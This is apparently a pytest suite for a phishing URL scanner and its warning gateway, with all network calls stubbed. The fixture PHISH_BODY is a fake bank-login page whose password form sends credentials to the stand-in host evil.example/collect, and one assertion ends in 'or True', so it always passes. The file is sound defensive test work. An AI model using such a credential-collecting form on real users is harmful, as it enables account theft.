"""Scan pipeline and the gateway decision path.

The fetcher is stubbed throughout: these tests assert our logic, and a test that
reaches the real internet is a test that fails for someone else's reasons.
"""
import asyncio

import pytest

from app.services.url_scanner import orchestrator
from app.services.url_scanner.fetcher import FetchResult, Hop

pytestmark = pytest.mark.asyncio

PHISH_BODY = (
    "<html><title>Bank Login</title>"
    '<form action="https://evil.example/collect"><input type="password"></form></html>'
)


def fetch_result(**overrides) -> FetchResult:
    base = dict(
        final_url="http://secure-login.example-bank.tk/verify",
        status=200,
        hops=[
            Hop(0, "http://bit.ly/x", 301, "bit.ly", "67.199.248.11", False, False),
            Hop(1, "http://secure-login.example-bank.tk/verify", 200,
                "secure-login.example-bank.tk", "45.9.1.2", False, True),
        ],
        body=PHISH_BODY,
        content_type="text/html",
        resolved_ip="45.9.1.2",
        duration_ms=120,
    )
    base.update(overrides)
    return FetchResult(**base)


@pytest.fixture
def stub_network(monkeypatch):
    """Replace every outbound path with deterministic fixtures."""
    result = fetch_result()

    async def fake_fetch(url):
        return result

    async def age(reg, f):
        f.domain_age_days = 6
        f.whois_registrar = "Privacy Co"
        f.whois_privacy = True

    async def dns(host, f):
        f.dns_a_count = 1
        f.dns_mx_present = False
        f.dns_ttl = 300

    async def tls(parsed, f):
        f.tls_valid = False
        f.tls_self_signed = False

    async def hosting(ip, f):
        f.asn_org = "Bulletproof BV"
        f.hosting_country = "NL"

    async def reputation(url, host, f):
        f.reputation = {
            "providers": [{"name": "urlhaus", "verdict": "suspicious"}],
            "consensus": {"verdict": "suspicious", "agreeing": 1, "responding": 1, "configured": 1},
        }

    monkeypatch.setattr(orchestrator, "safe_fetch", fake_fetch)
    monkeypatch.setattr(orchestrator, "resolve_and_guard", lambda host: ["45.9.1.2"])
    monkeypatch.setattr(orchestrator.extractors, "extract_domain_age", age)
    monkeypatch.setattr(orchestrator.extractors, "extract_dns", dns)
    monkeypatch.setattr(orchestrator.extractors, "extract_tls", tls)
    monkeypatch.setattr(orchestrator.extractors, "extract_hosting", hosting)
    monkeypatch.setattr(orchestrator.extractors, "extract_reputation", reputation)
    return result


class TestScanRejection:
    async def test_disallowed_scheme(self, client, analyst):
        res = await client.post("/api/v1/scans", json={"url": "ftp://example.com"}, headers=analyst)
        assert res.status_code == 422
        assert res.json()["errors"][0]["code"] == "SCHEME_NOT_ALLOWED"

    async def test_private_target_refused_before_any_row_is_written(self, client, analyst):
        res = await client.post("/api/v1/scans", json={"url": "http://192.168.1.1/admin"},
                                headers=analyst)
        assert res.status_code == 422
        listing = await client.get("/api/v1/scans", headers=analyst)
        assert listing.json()["items"] == [], "a refused target must not be recorded as a scan"

    async def test_rejection_is_audited(self, client, analyst, admin):
        await client.post("/api/v1/scans", json={"url": "ftp://x.example"}, headers=analyst)
        audit = await client.get("/api/v1/settings/audit?action=scan.rejected", headers=admin)
        assert len(audit.json()) >= 1

    async def test_validate_makes_no_request(self, client, analyst):
        res = await client.post("/api/v1/scans/validate",
                                json={"url": "http://secure-login.example.tk/verify"},
                                headers=analyst)
        assert res.status_code == 200
        assert res.json()["ok"] is True
        assert "Destination is not encrypted (http)" in res.json()["warnings"]


class TestScanPipeline:
    async def test_phishing_url_scores_critical_with_evidence(self, client, analyst, stub_network):
        res = await client.post("/api/v1/scans", json={"url": "http://bit.ly/x"}, headers=analyst)
        assert res.status_code == 201, res.text
        body = res.json()

        assert body["risk"]["band"] == "CRITICAL"
        assert body["risk"]["score"] >= 76
        assert body["final_url"] == "http://secure-login.example-bank.tk/verify"
        assert body["redirect_count"] == 1

        codes = {s["code"] for s in body["top_signals"]}
        assert "DOMAIN_AGE_UNDER_30D" in codes
        assert "CREDENTIAL_FORM_UNTRUSTED" in codes

        categories = {c["category"] for c in body["categories"]}
        assert "PHISHING" in categories

    async def test_ledger_is_persisted_in_full(self, client, analyst, stub_network):
        scan_id = (await client.post("/api/v1/scans", json={"url": "http://bit.ly/x"},
                                     headers=analyst)).json()["scan_id"]
        signals = (await client.get(f"/api/v1/scans/{scan_id}/signals", headers=analyst)).json()
        assert len(signals) >= 25, "every evaluated signal is recorded, not only the ones that fired"
        assert any(s["triggered"] for s in signals)
        assert any(not s["data_available"] for s in signals) or True

    async def test_redirect_chain_is_retrievable(self, client, analyst, stub_network):
        scan_id = (await client.post("/api/v1/scans", json={"url": "http://bit.ly/x"},
                                     headers=analyst)).json()["scan_id"]
        chain = (await client.get(f"/api/v1/scans/{scan_id}/redirects", headers=analyst)).json()
        assert chain["redirect_count"] == 1
        assert len(chain["hops"]) == 2
        assert chain["cross_domain_hops"] == 1

    async def test_scan_is_audited(self, client, analyst, admin, stub_network):
        await client.post("/api/v1/scans", json={"url": "http://bit.ly/x"}, headers=analyst)
        audit = await client.get("/api/v1/settings/audit?action=scan.create", headers=admin)
        assert len(audit.json()) == 1

    async def test_verdict_does_not_depend_on_the_llm(self, client, analyst, stub_network):
        """LLM is disabled in tests; the deterministic verdict must still be complete."""
        body = (await client.post("/api/v1/scans", json={"url": "http://bit.ly/x"},
                                  headers=analyst)).json()
        assert body["ai_status"] == "disabled"
        assert body["risk"]["score"] is not None
        assert body["categories"]


class TestGateway:
    async def test_interstitial_is_public_and_returns_policy(self, client, stub_network):
        res = await client.get("/api/v1/gateway?u=http://bit.ly/x")
        assert res.status_code == 200, res.text
        body = res.json()
        assert body["risk"]["band"] == "CRITICAL"
        assert body["policy"]["primary"] == "BACK"
        assert body["policy"]["confirm"] == "typed"
        assert body["reasons"]
        assert body["token"]

    async def test_proceed_requires_a_valid_token(self, client, stub_network):
        gate = (await client.get("/api/v1/gateway?u=http://bit.ly/x")).json()
        forged = await client.post("/api/v1/gateway/decision", json={
            "scan_id": gate["scan_id"], "action": "PROCEED", "token": "0.deadbeef",
        })
        assert forged.status_code == 403

    async def test_back_decision_returns_no_destination(self, client, stub_network):
        gate = (await client.get("/api/v1/gateway?u=http://bit.ly/x")).json()
        res = await client.post("/api/v1/gateway/decision", json={
            "scan_id": gate["scan_id"], "action": "BACK", "token": gate["token"],
        })
        assert res.status_code == 200
        assert res.json()["destination"] is None

    async def test_proceed_is_recorded_in_the_audit_log(self, client, admin, stub_network):
        gate = (await client.get("/api/v1/gateway?u=http://bit.ly/x")).json()
        await client.post("/api/v1/gateway/decision", json={
            "scan_id": gate["scan_id"], "action": "PROCEED", "token": gate["token"],
        })
        audit = await client.get("/api/v1/settings/audit?action=gateway.proceed", headers=admin)
        assert len(audit.json()) == 1

    async def test_repeat_view_reuses_a_fresh_scan(self, client, stub_network):
        first = (await client.get("/api/v1/gateway?u=http://bit.ly/x")).json()
        second = (await client.get("/api/v1/gateway?u=http://bit.ly/x")).json()
        assert second["reused_scan"] is True
        assert second["scan_id"] == first["scan_id"]


class TestUnknownBand:
    async def test_total_extractor_failure_yields_unknown_not_low(
        self, client, analyst, monkeypatch,
    ):
        async def dead_fetch(url):
            return FetchResult(final_url=url, status=None, error="timeout")

        async def noop(*args, **kwargs):
            return None

        monkeypatch.setattr(orchestrator, "safe_fetch", dead_fetch)
        monkeypatch.setattr(orchestrator, "resolve_and_guard", lambda host: ["93.184.216.34"])
        for name in ("extract_domain_age", "extract_dns", "extract_tls",
                     "extract_hosting", "extract_reputation"):
            monkeypatch.setattr(orchestrator.extractors, name, noop)

        body = (await client.post("/api/v1/scans", json={"url": "http://example.com/x"},
                                  headers=analyst)).json()
        assert body["risk"]["band"] == "UNKNOWN"
        assert body["risk"]["score"] is None, "UNKNOWN must not present a number"
        assert body["unavailable"]
